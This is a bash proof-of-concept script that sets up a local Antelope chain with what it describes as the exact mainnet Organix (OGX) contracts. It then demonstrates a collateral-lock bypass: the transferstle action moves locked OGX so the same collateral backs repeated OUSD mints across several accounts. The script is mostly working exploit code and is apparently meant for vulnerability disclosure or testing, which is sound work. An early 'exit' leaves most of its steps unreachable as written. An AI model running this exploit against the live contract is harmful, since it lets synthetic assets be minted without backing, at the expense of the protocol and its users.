#!/usr/bin/env bash
# OGX (Organix) collateral-lock bypass via core.ogx::transferstle — local Antelope Leap v5.0.3 reproduction
# Deploys the EXACT mainnet WASM (sha256/code_hash verified) for core.ogx, log.ogx, pools.ogx, organixtoken, switch.ogx.
# Read-only w.r.t. mainnet: local nodeos only.
set -euo pipefail
DIR="$(cd "$(dirname "$0")" && pwd)/wasm"
DATA=${OGX_DATA:-/tmp/ogx_poc}
URL=http://127.0.0.1:18893
WALLET=ogxpoc
DEV_PRIV=5KQwrPbwdL6PhXujxW37FSSQZ1JiwsST4cqQzDeyXtP79zkvFD3
DEV_PUB=EOS6MRyAjQq8ud7hVNYcfnVPJqcVpscN5So8BhtHuGYqET5GDW5CV
mkdir -p "$DATA"
if [ -f "$DATA/nodeos.pid" ]; then kill "$(cat "$DATA/nodeos.pid")" 2>/dev/null || true; sleep 1; fi
pkill -f "nodeos.*--data-dir $DATA/data" 2>/dev/null || true
rm -rf "$DATA/data" "$DATA/config"; mkdir -p "$DATA/data" "$DATA/config"
nodeos --data-dir "$DATA/data" --config-dir "$DATA/config" \
  --http-server-address 127.0.0.1:18893 --p2p-listen-endpoint 127.0.0.1:19893 \
  --max-transaction-time 2000 --enable-stale-production --producer-name eosio \
  --plugin eosio::chain_api_plugin --plugin eosio::producer_api_plugin --plugin eosio::http_plugin \
  --delete-all-blocks --verbose-http-errors --contracts-console > "$DATA/nodeos.log" 2>&1 &
echo $! > "$DATA/nodeos.pid"
trap 'kill "$(cat "$DATA/nodeos.pid")" 2>/dev/null || true' EXIT
for i in $(seq 1 60); do
  if curl -s --max-time 3 "$URL/v1/chain/get_info" >/dev/null 2>&1; then break; fi
  sleep 1
done
rm -f "$HOME/eosio-wallet/$WALLET.wallet"
cleos wallet create -n "$WALLET" --file "$DATA/pw.txt" >/dev/null
cleos wallet unlock -n "$WALLET" --password "$(cat "$DATA/pw.txt")" >/dev/null 2>&1 || true
cleos wallet import -n "$WALLET" --private-key "$DEV_PRIV" >/dev/null
C="cleos -u $URL"
for a in core.ogx log.ogx synth.ogx reward.ogx fee.ogx burn.ogx dist.ogx admin.ogx switch.ogx pools.ogx organixtoken organixadmin treasury attacker user1 user2 user3; do
  $C create account eosio "$a" "$DEV_PUB" >/dev/null 2>&1 || true
done
setself() {
  local a=$1; local extra=$2
  $C set account permission "$a" active "{\"threshold\":1,\"keys\":[{\"key\":\"$DEV_PUB\",\"weight\":1}],\"accounts\":[$extra],\"waits\":[]}" owner -p "$a@owner" >/dev/null
}
setself core.ogx '{"permission":{"actor":"core.ogx","permission":"eosio.code"},"weight":1},{"permission":{"actor":"pools.ogx","permission":"eosio.code"},"weight":1}'
setself pools.ogx '{"permission":{"actor":"pools.ogx","permission":"eosio.code"},"weight":1},{"permission":{"actor":"core.ogx","permission":"eosio.code"},"weight":1}'
setself switch.ogx '{"permission":{"actor":"switch.ogx","permission":"eosio.code"},"weight":1}'
for a in log.ogx synth.ogx reward.ogx fee.ogx burn.ogx dist.ogx; do
  $C set account permission "$a" active "{\"threshold\":1,\"keys\":[{\"key\":\"$DEV_PUB\",\"weight\":1}],\"accounts\":[{\"permission\":{\"actor\":\"core.ogx\",\"permission\":\"eosio.code\"},\"weight\":1}],\"waits\":[]}" owner -p "$a@owner" >/dev/null
done
for a in core.ogx log.ogx pools.ogx organixtoken switch.ogx; do
  $C set code "$a" "$DIR/$a.wasm" >/dev/null
  $C set abi "$a" "$DIR/$a.abi" >/dev/null
done
# verify deployed exact mainnet code hashes
for pair in core.ogx:8056c9df22aad6e91cd65caa78281cd22983e9b022387d8e1e6ffbb9dabda0c7 log.ogx:0dfaa58e494cbfa40b06be5e8c06f18655a1380bc4c1075ab53fc6e7e4029bd6 pools.ogx:9a2026181fd8b863f580b8cd4c2dae5470c545b85097bc86a1652e7c3b902220 organixtoken:f6a2939074d69fc194d4b7b5a4d2c24e2766046ddeaa58b63ddfd579a0193623 switch.ogx:3ecf74ec4ec73854930aa13246192013d9c3fb8aeb6c092ac4695511e673c375; do
  acct=${pair%%:*}; want=${pair##*:}
  got=$(curl -s -X POST "$URL/v1/chain/get_code_hash" -d "{\"account_name\":\"$acct\"}" | python3 -c "import sys,json; print(json.load(sys.stdin)['code_hash'])")
  [ "$got" = "$want" ] || { echo "CODE HASH MISMATCH $acct: got=$got want=$want"; exit 1; }
  echo "code_hash_ok $acct $got"
done
# initialize core.ogx state mirroring mainnet parameters
$C push action core.ogx editglobal '{"status":1,"issuer_code":"core.ogx","rewards_distribution":"dist.ogx","reward_escrow_code":"reward.ogx","synth_escrow_code":"synth.ogx","fee_pool_code":"fee.ogx","burn_code":"burn.ogx","log_code":"log.ogx"}' -p core.ogx@active >/dev/null
$C push action core.ogx editfeepool '{"max_exchange_fee_rate":"10000000","fee_period_length":2,"fee_period_duration":604800,"min_fee_period_duration":86400,"max_fee_period_duration":5184000,"target_threshold":"1000000"}' -p core.ogx@active >/dev/null
$C push action core.ogx editexchange '{"waiting_period_secs":110}' -p core.ogx@active >/dev/null
$C push action core.ogx editexrate '{"rate_stale_period":604800,"oracle_future_limit":360,"exchange_rate_length":128}' -p core.ogx@active >/dev/null
$C push action core.ogx editexstate '{"max_entries_in_queue":12}' -p core.ogx@active >/dev/null
$C push action core.ogx editliquid '{"liquidation_delay":60,"min_liquidation_delay":60,"max_liquidation_delay":2592000,"liquidation_ratio":"40000000","max_liquidation_ratio":"100000000","ratio_from_target_buffer":"200000000","liquidation_penalty":"10000000","max_liquidation_penalty":"25000000"}' -p core.ogx@active >/dev/null
$C push action core.ogx editissuer '{"max_minimum_staking_time":604800,"minimum_stake_time":259200}' -p core.ogx@active >/dev/null
$C push action core.ogx editissuance '{"total_issuer_count":1913,"issuance_ratio":"12500000","max_issuance_ratio":"100000000"}' -p core.ogx@active >/dev/null
$C push action core.ogx editsupply '{"last_mint_event":'$(date +%s)',"week_counter":99,"minter_reward":"0.20000000 OGX","initial_weekly_supply":"1442307.69230000 OGX","max_minter_reward":"20.00000000 OGX","mint_period_duration":604800,"inflation_start_date":0,"mint_buffer":86400,"supply_decay_start":40,"supply_decay_end":234,"decay_rate":"1250000","terminal_supply_rate_annual":"2500000"}' -p core.ogx@active >/dev/null
$C push action core.ogx editreescrow '{"total_escrowed_balance":"0.00000000 OGX","max_vesting_entries":260,"reward_period_duration":31449600}' -p core.ogx@active >/dev/null
$C push action core.ogx editsyescrow '{"total_vested_balance":"0.00000000 OGX","max_vesting_entries":32}' -p core.ogx@active >/dev/null
$C push action core.ogx create '{"issuer":"core.ogx","maximum_supply":"1000000000.00000000 OGX"}' -p core.ogx@active >/dev/null
$C push action core.ogx create '{"issuer":"core.ogx","maximum_supply":"100000000.00000000 OUSD"}' -p core.ogx@active >/dev/null
$C push action core.ogx create '{"issuer":"core.ogx","maximum_supply":"100000.00000000 OBTC"}' -p core.ogx@active >/dev/null
$C push action core.ogx addsynth '{"sym":"8,OUSD","max_supply_to_purge":"100000.00000000 OUSD"}' -p core.ogx@active >/dev/null
$C push action core.ogx addsynth '{"sym":"8,OBTC","max_supply_to_purge":"100000.00000000 OUSD"}' -p core.ogx@active >/dev/null
$C push action core.ogx addsynthfee '{"synth":"8,OUSD","rate":"300000","ref_rate":"10000000"}' -p core.ogx@active >/dev/null
$C push action core.ogx addsynthfee '{"synth":"8,OBTC","rate":"300000","ref_rate":"10000000"}' -p core.ogx@active >/dev/null
$C push action core.ogx initfeepool '{}' -p core.ogx@active >/dev/null
$C push action core.ogx editfpstate '{"fee_period_length":2}' -p core.ogx@active >/dev/null
# fresh oracle rates: OGX at the exact last mainnet rate 149168e-8 USD; OUSD 1e-8; OBTC 100e-8 (scaled same as local)
NOW=$(date +%s)
$C push action core.ogx setrate '{"sym":"8,OGX","rate":"149168","timestamp":1705494099}' -p core.ogx@active >/dev/null
$C push action core.ogx setrate '{"sym":"8,OUSD","rate":"100000000","timestamp":1606288382}' -p core.ogx@active >/dev/null
$C push action core.ogx setrate '{"sym":"8,OBTC","rate":"10000000000","timestamp":1705494099}' -p core.ogx@active >/dev/null
# fund treasury and attacker with OGX (market acquisition model, admin-local)
$C push action core.ogx issue '{"to":"core.ogx","quantity":"200000.00000000 OGX","memo":"local poc funding"}' -p core.ogx@active >/dev/null
$C push action core.ogx transfer '{"from":"core.ogx","to":"attacker","quantity":"100000.00000000 OGX","memo":"buy OGX on market"}' -p core.ogx@active >/dev/null
echo "=== SETUP DONE ==="
# 1) Attacker mints max OUSD against 100,000 OGX collateral
echo "--- STEP 1: issurmsynths attacker (collateral 100000 OGX)"
set +e
$C push action core.ogx issurmsynths '{"amount":"attacker"}' -p attacker@active > $DATA/stale_step1.txt 2>&1
rc=$?
set -e
echo "STEP1_EXIT=$rc"
cat $DATA/stale_step1.txt
exit $rc
echo "--- balances after mint"
$C get table core.ogx attacker accounts
# 2) Normal transfer of 90,000 OGX must revert (collateral lock)
echo "--- STEP 2: normal transfer attacker->user1 90000 OGX (expected revert)"
set +e
$C push action core.ogx transfer '{"from":"attacker","to":"user1","quantity":"90000.00000000 OGX","memo":"normal"}' -p attacker@active 2>&1 | tee "$DATA/step2_err.txt" | tail -12
echo "normal_exit=${PIPESTATUS[0]}"
set -e
# 3) transferstle of same 90,000 OGX succeeds, bypassing lock
echo "--- STEP 3: transferstle attacker->user1 90000 OGX (expected success)"
$C push action core.ogx transferstle '{"from":"attacker","to":"user1","quantity":"90000.00000000 OGX","memo":"bypass"}' -p attacker@active 2>&1 | tail -5
echo "attacker_after_transferstle:"; $C get table core.ogx attacker accounts
echo "user1_after_transferstle:"; $C get table core.ogx user1 accounts
# 4) user1 mints OUSD against the SAME 90,000 OGX received from attacker's already-encumbered collateral
echo "--- STEP 4: issurmsynths user1 (same OGX reused as collateral)"
$C push action core.ogx issurmsynths '{"amount":"user1"}' -p user1@active 2>&1 | tail -4
echo "user1_after_mint:"; $C get table core.ogx user1 accounts
# 5) user1 transferstle to user2, user2 issues OUSD; 3rd reuse.
echo "--- STEP 5: transferstle user1->user2 90000 OGX"
$C push action core.ogx transferstle '{"from":"user1","to":"user2","quantity":"90000.00000000 OGX","memo":"bypass2"}' -p user1@active 2>&1 | tail -5
echo "--- STEP 6: issurmsynths user2"
$C push action core.ogx issurmsynths '{"amount":"user2"}' -p user2@active 2>&1 | tail -4
echo "--- STEP 7: transferstle user2->user3 90000 OGX"
$C push action core.ogx transferstle '{"from":"user2","to":"user3","quantity":"90000.00000000 OGX","memo":"bypass3"}' -p user2@active 2>&1 | tail -5
echo "--- STEP 8: issurmsynths user3"
$C push action core.ogx issurmsynths '{"amount":"user3"}' -p user3@active 2>&1 | tail -4
echo "=== FINAL STATE ==="
for a in attacker user1 user2 user3; do echo "account $a:"; $C get table core.ogx $a accounts; done
echo "stat OUSD:"; $C get table core.ogx OUSD stat
echo "stat OGX:"; $C get table core.ogx OGX stat
# 9) demonstrate attacker now undercollateralised: cannot mint more; claimfees fails
echo "--- STEP 9: attacker additional issuesynths 1 OUSD (expected fail: Amount too large)"
set +e
$C push action core.ogx issuesynths '{"account":"attacker","amount":"1.00000000 OUSD"}' -p attacker@active 2>&1 | tail -8 || true
set -e
echo "=== POC COMPLETE ==="
